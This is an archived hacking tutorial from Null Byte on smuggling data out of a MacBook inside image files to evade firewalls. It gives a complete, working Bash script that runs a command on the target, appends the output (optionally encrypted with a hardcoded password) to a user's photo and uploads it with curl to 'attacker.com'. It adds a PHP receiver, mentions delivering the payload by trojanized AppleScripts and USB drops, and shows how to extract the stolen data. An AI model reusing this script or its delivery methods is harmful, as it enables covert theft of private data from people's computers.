---
title: "Use Images to Smuggle Data Through Firewalls"
description: "Data can be injected into images quickly without the use of metadata tools. Attackers may use this knowledge to exfiltrate sensitive information from a..."
pubDate: 2019-07-01
updatedDate: 2020-07-01
cover: ./cover.webp
tags: ["Archive", "Null Byte", "Exfiltration", "Defense Evasion", "Steganography", "Firewall", "macOS"]
---

> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/hacking-macos-use-images-smuggle-data-through-firewalls-0197128/) before 2022 and is reproduced here for archival purposes.

Data can be injected into images quickly without the use of metadata tools. Attackers may use this knowledge to exfiltrate sensitive information from a MacBook by sending the pictures to ordinary file-sharing websites.

Continuing on the topics of [DPI evasion](https://null-byte.wonderhowto.com/how-to/stealthfully-sniff-wi-fi-activity-without-connecting-target-router-0183444/), [payload obfuscation](https://null-byte.wonderhowto.com/how-to/hacking-macos-hide-payloads-inside-photo-metadata-0196815/), and [utilizing popular websites to bypass firewalls](https://null-byte.wonderhowto.com/how-to/use-microsoft-domains-bypass-firewalls-execute-payloads-0196505/), we'll be looking at an alternative way of embedding data into images. Unlike [using metadata tags to store payloads inside a picture](https://null-byte.wonderhowto.com/how-to/hacking-macos-hide-payloads-inside-photo-metadata-0196815/), this method involves injecting text directly into the footer of the image file.

## Understanding the Attack

A simple Bash script was created for this article to demonstrate how an attacker can easily exfiltrate data inside images found on a target Mac computer. The script is below, and it's [available on my GitHub](https://gist.github.com/tokyoneon/27fff84233ebd073288941a88854e9ee) as well.

```bash
#!/bin/bash

# `if` statement to detemine if the message is a 'response' one
# This is the command being executed and embedded in the photo.
# Single-quotes are used here to help with escaping special
# characters within the desired command(s).
exfilData='ls -lah "/Users/$USER/"'

# Where the attackers PHP server is located. This needs to be
# updated to use a public domain, like Dropbox or something
# with an official API.
exfilSite="https://attacker.com/index.php"

# If no suitable image is found on the target computer, this
# image will be downloaded and used instead. By default, the
# script tries to use an image already on the MacBook to
# minimize the amount of traffic originating the device.
tmpImage="https://support.apple.com/content/dam/edam/applecare/images/en_US/repair/psp-repair_2x.png"

# The `find` command used to locate a suitable image to embed
# data into. It will check the users home (~) directory for the
# first (-print -quit) JPG, JPEG, or PNG smaller than 100k.
# The filesize maximum and filetypes are somewhat arbitrary.
# The size can be increased and the filetypes can be expanded
# to use MP3, PDF, and MOV files, for example.
findImage="$(find ~ -type f -size -100k \( -iname '*.jp*g' -o -iname '*.png' \) -print -quit)"

# If the encryption option is enabled, the password is hardcoded
# into the payload for convenience, making it possible to
# reverse engineer and decrypt the exfiltrated data inside the
# image. This is a quick and dirty solution.
pass="password123"

# An `if` statement to detect if a suitable PNG or JPG was
# discovered. If not, it will download the backup image
# defined earlier in the script (tmpImage).
if [[ ! -f "$findImage" ]]; then
  # Curl will silently (-s) download the backup image and
  # save it (-o) into the /tmp directory with the i.jpg filename.
  curl -s "$tmpImage" -o "/tmp/i.jpg"
  # The backup image is set into the exfilImage variable for
  # later commands.
  exfilImage="/tmp/i.jpg"
else
  # If a suitable image is discovered, the exfilImage variable
  # is set for later commands.
  exfilImage="$findImage"
fi

# It may or may not be desirable to encrypt the payload output
# before embedding it into the image. Set to `1` to enable
# encryption, set to `0` to disable it.
useEncrypt='1'

# An `if` statement to determine the value of the exfilType
# variable. If `1` it will encrypt with openssl (LibreSSL).
# Otherwise, it will not encrypt.
if [[ "$useEncrypt" = '1' ]]; then
  # OpenSSL is used to encrypt (enc) the payload output
  # as well as encode (-a -A) the encrypted data with a
  # password (-pass).
  exfilData="$(openssl enc -aes-256-cbc -a -A -in <(eval $exfilData) -pass pass:$pass)"
else
  # If encryption isn't used, Bash will evaluable the variable
  # and execute it as a command.
  exfilData="$(eval $exfilData)"
fi

# Printf is used to embed the command output directly into
# image. It will append (>>) the data on a newline (\n\n).
# The newlines make it easy to quickly extract the data
# after it has been delivered to the attacker.
printf '\n\n%s' "$exfilData" >> "$exfilImage"

# Curl will exfiltrate the image to the attackers PHP
# server.
curl -F "image=@$exfilImage" "$exfilSite"
```

The script will first execute an arbitrary command (e.g., [system_profiler](https://null-byte.wonderhowto.com/how-to/hacking-macos-perform-situational-awareness-attacks-part-1-using-system-profiler-arp-0186422/)). The output of that command is the data the attacker wishes to exfiltrate. The script will then attempt to locate a JPEG or PNG image in the target's home (~/) directory and inject the output of the command directly into the picture. The image is then immediately uploaded (smuggling the data) to any website the attacker desires.

Below is an example of a small image file opened with the **nano** text editor in Kali. We can see the image produces some unusual characters as photos aren't meant to be opened with text editors.

```
ï¿½PNG
^Z
^@^@^@
IHDR^@^@^Dï¿½^@^@^A^@^H^F^@^@^@ï¿½^Ebk^@^@^L^WiCCPICC Profile^@^@Hï¿½ï¿½W^GXSï¿½^Vï¿½[ï¿½     %ï¿½J     ï¿½A4ï¿½&%ï¿½Hï¿½ï¿½FH^B  %ï¿½^T^Tï¿½
Wp-ï¿½ï¿½`Yï¿½U^Q^Eï¿½^Bï¿½Zï¿½`aï¿½ï¿½-ï¿½ï¿½ï¿½Å
ï¿½7      ï¿½ï¿½ï¿½}ï¿½ï¿½ï¿½ï¿½o2?ï¿½ï¿½ï¿½?3ç¹ï¿½^L^@ï¿½jï¿½Tï¿½ï¿½j^CP Qï¿½^R^cXiï¿½^Y,R^O@^A^Eï¿½ï¿½(`ï¿½ï¿½Ë¥ï¿½ï¿½ï¿½(^@ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½5ï¿½ï¿½ï¿½ï¿½N*ï¿½ï¿½|ï¿½_ï¿½ï¿½@(ï¿½^Cï¿½ï¿½Aï¿½%ï¿½ï¿½^K ï¿½^K^@6ï¿½/ï¿½)^@ ï¿½Aï¿½ï¿½Tï¿½Tï¿½ï¿½ f$
ï¿½ï¿½_cï¿½ï¿½N^Uï¿½"^RT#ï¿½Ûï¿½ï¿½H^UÖï¿½ï¿½$+&vï¿½ï¿½B,Pï¿½Uï¿½ï¿½"eD2ï¿½t^@Pï¿½/^Oï¿½^XÆº^B^Hï¿½^P^GeIï¿½cTï¿½ï¿½^Nbï¿½lq^XwH^GM^P+ï¿½I_ï¿½Byh"Ä°rï¿½Iï¿½^dï¿½Xï¿½$[^Vï¿½^Yï¿½ï¿½ï¿½dï¿½ï¿½Lï¿½ËyÉaï¿½ï¿½"!Wï¿½Oï¿½xG$
Å^R@ï¿½ï¿½DS^\`wï¿½ï¿½ï¿½ï¿½t':ï¿½ï¿½B7ï¿½6`ï¿½X'v^Pk^AAPa(/y0^[ï¿½ï¿½ï¿½Bï¿½ï¿½gwï¿½7ï¿½ï¿½ï¿½ï¿½7^Cï¿½^PNSï¿½ï¿½+ï¿½PZ,^Sï¿½ï¿½^T,^Nï¿½ï¿½    Y\      ^?ï¿½(ï¿½^Kï¿½ï¿½^[^@ï¿½7thï¿½ï¿½ï¿½W^?^[^Qï¿½ï¿½ï¿½6^Eï¿½kï¿½?ï¿½$
fï¿½ï¿½ï¿½^Tï¿½ï¿½ï¿½`^Uï¿½^A^[ï¿½&ï¿½
ï¿½^Dï¿½A^K8^@ï¿½ï¿½ï¿½ï¿½,ï¿½^@ï¿½ï¿½Û ^Kï¿½ï¿½gï¿½^OVï¿½^@ï¿½ $ï¿½ï¿½0^P#ï¿½^\ï¿½F^\^Q^Wï¿½^Kï¿½GBï¿½($^AIG2ï¿½^\Dï¿½(ï¿½^Yï¿½|ï¿½^\ï¿½@jï¿½ï¿½H=ï¿½^Kï¿½^_9ï¿½ï¿½F."7ï¿½nï¿½ ï¿½
ï¿½ï¿½b(^Ueï¿½ï¿½ï¿½
```

Scrolling down to the very bottom of the same file, we'll find what appears to be the output of some **[ls](https://null-byte.wonderhowto.com/how-to/hack-like-pro-linux-basics-for-aspiring-hacker-part-2-creating-directories-files-0147234/)** and **[system_profiler](https://null-byte.wonderhowto.com/how-to/hacking-macos-perform-situational-awareness-attacks-part-1-using-system-profiler-arp-0186422/)** commands.

```
ï¿½^D^^ï¿½'ï¿½?^?~ï¿½ï¿½ï¿½Pï¿½ï¿½"ï¿½fï¿½ï¿½"cï¿½5h^@wè¡Fï¿½^Kï¿½ï¿½x2VSï¿½Lï¿½P$]^Dï¿½ï¿½ï¿½ï¿½{hï¿½ï¿½ï¿½ï¿½ï¿½uL^fï¿½ï¿½iaï¿½ï¿½ï¿½ï¿½ï¿½ï¿½0pÝºuqg^Haï¿½Ggï¿½ï¿½@ï¿½Gï¿½^^ï¿½ï¿½ï¿½ï¿½<9f^Wï¿½ï¿½ï¿½ï¿½^O?ï¿½kHï¿½ï¿½"UCï¿½ï¿½<ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½f^?]^N^X0 dï¿½"g^WZï¿½Ç½tï¿½ï¿½ï¿½?ï¿½ï¿½ï¿½twuï¿½G|.ï¿½ï¿½yM~ï¿½k7ï¿½C^N9$eï¿½ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½?nÜ¸^Bg^WLï¿½ï¿½ï¿½^Pï¿½^L^Sï¿½ï¿½7ï¿½IWï¿½^Fï¿½Vï¿½ï¿½{ï¿½^]wï¿½Ê¸~ï¿½+Wï¿½ï¿½Ë¤^Fï¿½ï¿½N;ï¿½ï¿½ï¿½ï¿½ï¿½ÉWï¿½ï¿½×¥ï¿½Vg^_-,,^Lï¿½lï¿½ï¿½2ï¿½~ï¿½vï¿½ï¿½ï¿½ï¿½P.bï¿½$
ï¿½Xrï¿½^U^U^Uï¿½ï¿½Dï¿½ï¿½ï¿½lï¿½^Zï¿½J^Wï¿½ï¿½Tï¿½ï¿½ï¿½ï¿½<ï¿½^Dï¿½aï¿½ï¿½ï¿½ï¿½gï¿½cËsï¿½9[$ï¿½sï¿½~ï¿½ï¿½i(;gÎï¿½L(ï¿½ï¿½ï¿½^[kLï¿½)o6m:ï¿½ï¿½ï¿½Ü¶'ï¿½ï¿½uï¿½~ï¿½ï¿½%G^\qï¿½]ï¿½ï¿½mkï¿½ï¿½Õ«Wï¿½Fï¿½^^ï¿½Eï¿½kM^O^Zï¿½ï¿½[ï¿½ï¿½ï¿½ï¿½ï¿½^Zï¿½ï¿½ï¿½dï¿½f6Jï¿½ï¿½
ï¿½4a3^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½ï¿½v" Ã¨Uï¿½ï¿½^E-ï¿½Z).       ï¿½ï¿½'ï¿½#Iï¿½Xï¿½ï¿½jZ']Fï¿½^?ï¿½ï¿½ï¿½ï¿½ï¿½^?ï¿½ï¿½ï¿½ï¿½+ï¿½ï¿½ï¿½ê©§ï¿½ï¿½+ï¿½ï¿½'T0Ç¹ï¿½ï¿½^[k$ï¿½ï¿½|ï¿½ï¿½ï¿½^[ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½v
 ^ï¿½ï¿½mï¿½^Vï¿½i;ï¿½vï¿½ï¿½'nï¿½9sfï¿½ï¿½Ç®\ï¿½mï¿½ï¿½ï¿½ï¿½ï¿½â·ï¿½^Epï¿½=Ûµï¿½6ï¿½KÚ¥\ï¿½sï¿½ï¿½ï¿½Å½ï¿½^_ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½Ö¦fï¿½ï¿½ï¿½ï¿½qL;9Nï¿½ï¿½ï¿½B{ï¿½        'l^ï¿½dIï¿½>GsÞªï¿½ï¿½ï¿½ï¿½1ï¿½0fÌJSï¿½gï¿½aï¿½8ï¿½Z}ï¿½ï¿½V'Ývï¿½ï¿½6ï¿½ï¿½ï¿½ï¿½ï¿½^Epzï¿½O>ï¿½$1yï¿½ï¿½ï¿½ï¿½ï¿½ï¿½'ï¿½ï¿½:ï¿½ï¿½TbV9ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½tï¿½\
ï¿½uVdï¿½ï¿½ï¿½ï¿½Pfï¿½MH^X\{ï¿½qï¿½mï¿½e^@ï¿½ï¿½*xï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½@ï¿½^Eï¿½ï¿½ï¿½3ï¿½ï¿½ï¿½)ï¿½ï¿½sÏt1^Lï¿½,ï¿½ï¿½ï¿½ï¿½jï¿½ï¿½EKï¿½5ï¿½ï¿½^{ï¿½ï¿½Kï¿½^Nï¿½.ï¿½Iï¿½ï¿½ï¿½ï¿½ï¿½<^]+^Zï¿½^Fï¿½^[ï¿½ï¿½'ï¿½3yJ^ELBï¿½!nï¿½@ï¿½^Nï¿½ï¿½Fï¿½ï¿½ï¿½^\\Fï¿½8Dqqï¿½5+ï¿½tU^Nj7aG&^Wï¿½ï¿½ï¿½:ï¿½ï¿½s]ï¿½ï¿½ï¿½gï¿½]kï¿½xAï¿½^UWï¿½ï¿½Jpï¿½ï¿½yï¿½ï¿½ï¿½X^&ï¿½hï¿½ ï¿½ï¿½ï¿½ï¿½\*ï¿½ï¿½ï¿½tï¿½^Fï¿½ï¿½~ï¿½ï¿½ï¿½ï¿½kï¿½{ï¿½-ï¿½ï¿½H@/ï¿½ï¿½mï¿½ Jï¿½ï¿½gï¿½'^D^P@^@^A^D^P@^@^A^D^P@ï¿½ï¿½^$
ï¿½B ï¿½{.ï¿½ï¿½^P.ï¿½ï¿½^\^K^A^D^P@^@^A^D^P@^@^A^D^Pï¿½ï¿½^EZ^Sï¿½Ùï¿½oï¿½^Lï¿½^A^B^Ht^Fï¿½^G^^xï¿½Nï¿½:Ã½rï¿½^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B;ï¿½@ï¿½cï¿½ï¿½8ï¿½Ê ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½>^Bï¿½pï¿½ï¿½ï¿½Y^Q@^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^D:ï¿½^@!\'zï¿½ï¿½*^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½@ï¿½^H^PÂµï¿½;gE^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^$
ï¿½#ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½Qï¿½ï¿½ï¿½ï¿½
ï¿½ï¿½ï¿½gï¿½@ï¿½nÝ¬ï¿½Ö¯_^_Xï¿½bE@ï¿½E"^Qï¿½Hï¿½p6^Eo^P@^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^D^Pï¿½&ï¿½ï¿½oZï¿½6dÈï¿½ï¿½ï¿½{ï¿½îï¿½ï¿½ï¿½^e^Kï¿½ï¿½8ï¿½ï¿½ï¿½^Wcï¿½ysï¿½^U^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^Bï¿½ï¿½vAï¿½Ó§OJ^@g6j^Eï¿½nï¿½6ï¿½E^Hg$X"ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½Q@+ï¿½ï¿½ï¿½-ï¿½Kï¿½ï¿½ï¿½qï¿½ï¿½
!\6)ï¿½#ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½E ï¿½Lï¿½Vï¿½ï¿½ï¿½ï¿½UUÛ^W!ï¿½ï¿½`ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½@^[   ^PÂµ^Q,ï¿½E^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^D^P@ï¿½^H^Pï¿½^Y    ï¿½^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^Hï¿½ï¿½^@!\^[ï¿½rX^D^P@^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^Dï¿½^@!ï¿½ï¿½`ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^$
ï¿½bï¿½ï¿½ï¿½1/^Sï¿½m[cï¿½ï¿½D^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^AWï¿½P(^TØ°aï¿½ï¿½6]ï¿½~ï¿½ï¿½ï¿½ï¿½1/
ï¿½ï¿½J*^W6+X"ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½@ï¿½^Bï¿½p8ï¿½rï¿½Jï¿½j8ï¿½ï¿½ï¿½mï¿½F_ï¿½drï¿½ï¿½pï¿½ï¿½ï¿½PWï¿½B^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^D^P@^@ï¿½ï¿½^Eï¿½ï¿½MÃ¶ï¿½^K^W^FÖ®]^[ï¿½ï¿½ï¿½ï¿½ï¿½ï¿½uï¿½n3ï¿½pR^@7/ï¿½H$fï¿½ï¿½ï¿½ï¿½*ï¿½ï¿½ ï¿½ï¿½ï¿½Sï¿½^B^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^Dï¿½ï¿½h ^^ï¿½^Gï¿½/_^^xï¿½ï¿½w,^P
 ^BNï¿½9^3Bï¿½ï¿½ï¿½ïï¿½ëº£$ï¿½ï¿½ï¿½_Bï¿½'^]ï¿½xï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½^@^B^H ï¿½@ï¿½^Wï¿½ {Qmmj
ï¿½^Tï¿½Yï¿½[$^R      ï¿½ï¿½^Fpï¿½Î¼ï¿½+ï¿½ï¿½sï¿½Ìï¿½^]Sï¿½^_^?ï¿½ï¿½u=zï¿½X!
Fï¿½ï¿½Cå¯»iï¿½^R^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^D^P@^@^A^DZ$ï¿½VÂ·yRï¿½ï¿½Ï¹sï¿½>*{&ï¿½^O@ï¿½ï¿½qï¿½2ï¿½ï¿½^@^@^@^@IENDï¿½B`ï¿½

total 80
drwx------+ 19 user  staff   608B May  3 02:22 Desktop
drwxr-xr-x+ 17 user  staff   544B May  3 01:00 .
-rw-------   1 user  staff    55B May  3 01:00 .lesshst
drwx------  59 user  staff   1.8K May  2 23:48 .bash_sessions
-rw-------   1 user  staff    23K May  2 22:17 .bash_history
-rw-r--r--@  1 user  staff   8.0K May  2 22:11 .DS_Store
drwx------   7 user  staff   224B Apr 28 06:46 .Trash
drwx------+ 33 user  staff   1.0K Apr 26 21:33 Documents
drwx------@ 55 user  staff   1.7K Apr 25 06:58 Library
drwxr-xr-x  15 user  staff   480B Nov 18 11:36 .atom
drwx------+  4 user  staff   128B Nov 18 06:32 Downloads
drwx------   3 user  staff    96B Nov 18 05:51 .config
drwx------+  3 user  staff    96B Oct 29  2018 Movies
drwx------+  3 user  staff    96B Oct 29  2018 Music
drwx------+  3 user  staff    96B Oct 29  2018 Pictures
drwxr-xr-x+  4 user  staff   128B Oct 29  2018 Public
drwxr-xr-x   5 root  admin   160B Oct 29  2018 ..

Firewall:

    Firewall Settings:

      Mode: Allow all incoming connections
      Firewall Logging: Yes
      Stealth Mode: No
```

The [technical details](https://superuser.com/questions/782692/opened-a-jpg-picture-with-notepad-pasted-all-the-text-to-a-new-notepad-file) for how images can retain data is a bit beyond the scope of this article. What's important is the data found at the bottom of the picture doesn't corrupt the photo. Image viewers like Apple's [Preview](https://support.apple.com/guide/preview/welcome/mac) will continue to open the image without detecting data in the file. It also makes images an excellent transport mechanism for data exfiltration.

The script accomplishes the injection of data into the image file using [I/O redirection](https://www.tldp.org/LDP/abs/html/io-redirection.html). In the very same way it's possible to append (**>>**) data to a text file, the script will add the command output into the bottom of the image file.

## Why Exfiltrate Data Inside Images?

The primary benefit of exfiltrating data this way is firewall evasion. With [network-based firewall solutions](https://www.pfsense.org/), it's possible to observe every packet leaving a particular device on the network. Strict firewall policies make it difficult for an attacker to get large quantities of information out of the network. Smuggling data inside images helps solve this obstacle.

![Network traffic analysis log showing various packet details and protocols.](./01.webp)

## Understanding the Payload

Let's break down [the script](https://gist.github.com/tokyoneon/27fff84233ebd073288941a88854e9ee), line by line.

It starts with several variables that should be changed appropriately to fit the scenario. The first variable will determine which command(s) get executed on the target MacBook. The output of the command is embedded in the image file. The below example executes a simple **ls** command of the target's home directory. Single-quotes are used for this variable to help with [escaping characters](https://stackoverflow.com/questions/15783701/which-characters-need-to-be-escaped-when-using-bash). Be mindful of this when coming up with commands to execute.

```
exfilData='ls -lah "/Users/$USER/"'
```

There are many places the image can be exfiltrated to. With websites like Dropbox and Flickr, [official APIs](https://www.flickr.com/services/api/upload.api.html) exist to make file uploading as convenient as possible for an end-user (and the attacker). Similarly, curl can emulate POST requests, sending the image to file-sharing websites and other forums. For this demonstration, we'll use a simple PHP server setup on the attacker's system.

```
exfilSite="https://attacker.com/index.php"
```

As we'll see later in the script, it attempts to enumerate a viable image to save the output data into. However, if none are discovered, the script will download the below image, using it to smuggle the output data instead. The below URL links to a random image on one of Apple's domains, but can be literally any JPEG or PNG on the internet.

```
tmpImage="https://support.apple.com/content/dam/edam/applecare/images/en_US/repair/psp-repair_2x.png"
```

The script will try to **find** an image file (**-type f**) less than **100k** and containing the JPEG, JPG, or PNG file extension. It will use the first (**-print -quit**) image within this criteria as the exfiltration file. The file size requirements are mostly arbitrary. Smaller image files will make the uploading process quicker. These **find** options mainly were featured to show how refining the criteria can be done.

```
findImage="$(find ~ -type f -size -100k \( -iname '*.jp*g' -o -iname '*.png' \) -print -quit)"
```

The script supports the ability to encrypt the command output data before it's embedded into the image. Enable it with **1**, disable it with **0**.

```
useEncrypt='1'
```

With encryption enabled, the below password is used to password-protect the output data. It's hardcoded into the payload for convenience, which can make it possible to reverse engineer and decrypt the exfiltrated data inside the image but is meant to act as a quick and dirty solution. [Public-key_cryptography](https://en.wikipedia.org/wiki/Public-key_cryptography) would make more sense here.

```
pass="password123"
```

The remainder of the script doesn't need to be modified. All of the above variables are hardcoded into the below sections.

Below is the first of two **if** statements, which will determine whether or not a suitable JPEG or PNG file was detected and either use it in the following commands or download the Apple image defined in the "tmpImage" variable.

```
if [[ ! -f "$findImage" ]]; then
  curl -s "$tmpImage" -o "/tmp/i.jpg"
  exfilImage="/tmp/i.jpg"
else
  exfilImage="$findImage"
fi
```

The second **if** statement uses OpenSSL ([LibreSSL](https://www.libressl.org/) in macOS or Mac OS X) to encrypt the output data with the **$pass** variable password. Otherwise, it will not encrypt and inject the output data into the image in plaintext.

```
if [[ "$useEncrypt" = '1' ]]; then
  exfilData="$(openssl enc -aes-256-cbc -a -A -in <(eval $exfilData) -pass pass:$pass)"
else
  exfilData="$(eval $exfilData)"
fi
```

Here, we have the I/O redirection. Printf is used in append (**>>**) the command output into the image file. Newlines (**\n\n**) are added to separate the injected data from the raw image data, making it easier to extract in following commands.

```
printf '\n\n%s' "$exfilData" >> "$exfilImage"
```

Finally, the image is exfiltrated to the attacker's server using curl with the **-F** option to send the image.

```
curl -F "image=@$exfilImage" "$exfilSite"
```

## Start the PHP Server

The example used earlier in this article utilizes [File.io](https://www.file.io/) to store the exfiltrated image(s). While similar file-sharing websites are ideal for this attack, I'll quickly show how to use a local PHP server in Kali to intercept images.

Much like preparing a server for [screenshot exfiltration](https://null-byte.wonderhowto.com/how-to/hacking-macos-automate-screenshot-exfiltration-from-backdoored-macbook-0186598/), PHP is used to intercept images coming from the target's MacBook. It's covered in depth in that guide, so be sure to reference that for the setup details.


Save the below PHP code to a file called "index.php" and start the server with **php -S 0.0.0.0:80**.

```
<?php
    $file = date("dHis") . ".png";
    move_uploaded_file($_FILES['image']['tmp_name'], $file);
?>
```

## Deploy the Payload

There are several ways of getting a Mac user to execute some nefarious code. The simplest method for compromising a target involves social engineering them into opening [trojanized AppleScripts](https://null-byte.wonderhowto.com/how-to/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script-0184706/). That can be accomplished by performing USB dead drop attacks, [which macOS is highly susceptible to](https://null-byte.wonderhowto.com/how-to/hacking-macos-hack-mojave-10-14-with-self-destructing-payload-0187693/#jump-whyismacosvulnerabletousbdrops), or [remotely bypassing Gatekeeper](https://null-byte.wonderhowto.com/how-to/bypass-gatekeeper-exploit-macos-10-14-5-earlier-0198089/).

![](/img/archive/hacking-macos-use-images-smuggle-data-through-firewalls/02.gif)

For more on the subject of USB dead drops, check out our article on [hacking Wi-Fi passwords using USB dead drops](https://null-byte.wonderhowto.com/how-to/hack-wpa2-wi-fi-passwords-using-jedi-mind-tricks-usb-dead-drops-0185290/). It focuses on compromising Windows 10 targets but talks in-depth about using USB flash drives as attack vectors.


## Access the Exfiltrated Data

After the PHP server receives the exfiltrated image, extract the embedded data. If encryption is disabled in the payload, the exfiltrated data is easily extracted using the **[tail](https://null-byte.wonderhowto.com/how-to/hack-like-pro-linux-basics-for-aspiring-hacker-part-10-manipulating-text-0148539/)** command. Change the number (**-n**) of lines to print as needed.

```bash
~$ tail -n 20 image.png

1   ï¿½ï¿½ï¿½gï¿½@ï¿½nÝ¬ï¿½Ö¯_Xï¿½bE@ï¿½E"ï¿½Hï¿½p6o@@@@ï¿½&ï¿½ï¿½oZï¿½6dÈï¿½ï¿½ï¿½{ï¿½îï¿½ï¿½ï¿½

ï¿½ï¿½J*6+X"    ï¿½@ï¿½ï¿½p8ï¿½rï¿½Jï¿½j8ï¿½ï¿½ï¿½mï¿½F_ï¿½drï¿½ï¿½pï¿½ï¿½PWï¿½B@@@@ï¿½ï¿½ï¿½ï¿½MÃ¶ï¿½     ï¿½ï¿½!\rX@@@@ï¿½!ï¿½ï¿½`    ï¿½@   ,ï¿½E@@@@ï¿½        ï¿½ï¿½!\rX@@@@ï¿½!ï¿½ï¿½`    ï¿½@   ,ï¿½E@@@ï¿½qï¿½ï¿½`ï¿½ï¿½ï¿½1ï¿½
Fï¿½ï¿½Cå¯»iï¿½@@@@Z$ï¿½VÂ·yRï¿½ï¿½Ï¹sï¿½>*{&ï¿½@ï¿½ï¿½qï¿½2ï¿½ï¿½IENDï¿½B`ï¿½          ]ï¿½ï¿½ï¿½ï¿½uï¿½n3ï¿½pR7/ï¿½H$fï¿½ï¿½ï¿½*ï¿½ï¿½ ï¿½ï¿½ï¿½Sï¿½@@@@ï¿½ï¿½h ï¿½ï¿½/_xï¿½w,

     2  total 80
     3  drwx------+ 19 user  staff   608B May  3 02:22 Desktop
     4  drwxr-xr-x+ 17 user  staff   544B May  3 01:00 .
     5  -rw-------   1 user  staff    55B May  3 01:00 .lesshst
     6  drwx------  59 user  staff   1.8K May  2 23:48 .bash_sessions
     7  -rw-------   1 user  staff    23K May  2 22:17 .bash_history
     8  -rw-r--r--@  1 user  staff   8.0K May  2 22:11 .DS_Store
     9  drwx------   7 user  staff   224B Apr 28 06:46 .Trash
    10  drwx------+ 33 user  staff   1.0K Apr 26 21:33 Documents
    11  drwx------@ 55 user  staff   1.7K Apr 25 06:58 Library
    12  drwxr-xr-x  15 user  staff   480B Nov 18 11:36 .atom
    13  drwx------+  4 user  staff   128B Nov 18 06:32 Downloads
    14  drwx------   3 user  staff    96B Nov 18 05:51 .config
    15  drwx------+  3 user  staff    96B Oct 29  2018 Movies
    16  drwx------+  3 user  staff    96B Oct 29  2018 Music
    17  drwx------+  3 user  staff    96B Oct 29  2018 Pictures
    18  drwxr-xr-x+  4 user  staff   128B Oct 29  2018 Public
    19  drwxr-xr-x   5 root  admin   160B Oct 29  2018 ..
```

If encryption is enabled, OpenSSL ([LibreSSL](https://www.libressl.org/)) must be installed in Kali to decrypt the data. Be sure to install LibreSSL [version 2.8.2](https://ftp.openbsd.org/pub/OpenBSD/LibreSSL/libressl-2.8.2.tar.gz). In my test, [version 2.9.x](https://ftp.openbsd.org/pub/OpenBSD/LibreSSL/libressl-2.9.1-relnotes.txt) didn't seem to be compatible with Mojave's version of LibreSSL; the data wouldn't decrypt. However, you may have luck using [LibreSSL version 3.0 or newer](https://www.libressl.org/releases.html) for data taken from Mojave, Catalina, and maybe even Big Sur, but from what I can tell, they all use older versions of LibreSSL, so 2.8.2 is a good choice.

In Kali, start by downloading the LibreSSL tarball.

```bash
~$ wget 'https://ftp.openbsd.org/pub/OpenBSD/LibreSSL/libressl-2.8.2.tar.gz'

--2019-04-28 21:08:46--  https://ftp.openbsd.org/pub/OpenBSD/LibreSSL/libressl-2.8.2.tar.gz
Resolving ftp.openbsd.org (ftp.openbsd.org)... 129.128.5.191
Connecting to ftp.openbsd.org (ftp.openbsd.org)|129.128.5.191|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 3373599 (3.2M) [text/plain]
Saving to: âlibressl-2.8.2.tar.gzâ

libressl-2.8.2.tar.gz             100%[==============>]   3.22M   255KB/s    in 25s

2019-04-28 21:09:15 (133 KB/s) - âlibressl-2.8.2.tar.gzâ saved [3373599/3373599]
```

Decompress it with the following **[tar](https://null-byte.wonderhowto.com/how-to/linux-basics-for-aspiring-hacker-archiving-compressing-files-0166153/)** command to extract (**x**) the .gz (**z**) file (**f**).

```bash
~$ tar -xzf libressl-*.tar.gz

libressl-2.8.2/m4/check-hardening-options.m4
libressl-2.8.2/m4/check-libc.m4
libressl-2.8.2/m4/check-os-options.m4
libressl-2.8.2/m4/disable-compiler-warnings.m4
libressl-2.8.2/m4/libtool.m4

...

libressl-2.8.2/man/tls_load_file.3
libressl-2.8.2/man/tls_ocsp_process_response.3
libressl-2.8.2/man/tls_read.3
libressl-2.8.2/man/openssl.cnf.5
libressl-2.8.2/man/x509v3.cnf.5
libressl-2.8.2/man/Makefile.in
libressl-2.8.2/man/CMakeLists.txt
```

When that's done, change (**[cd](https://null-byte.wonderhowto.com/how-to/hack-like-pro-linux-basics-for-aspiring-hacker-part-2-creating-directories-files-0147234/)**) into the new libressl-*/ directory.

```bash
~$ cd libressl-*/
```

Use the **./configure** command to ensure everything is ready to build the application. It will take a few minutes to complete.

```bash
~$ ./configure && make

checking build system type... x86_64-pc-linux-gnu
checking host system type... x86_64-pc-linux-gnu
checking for a BSD-compatible install... /usr/bin/install -c
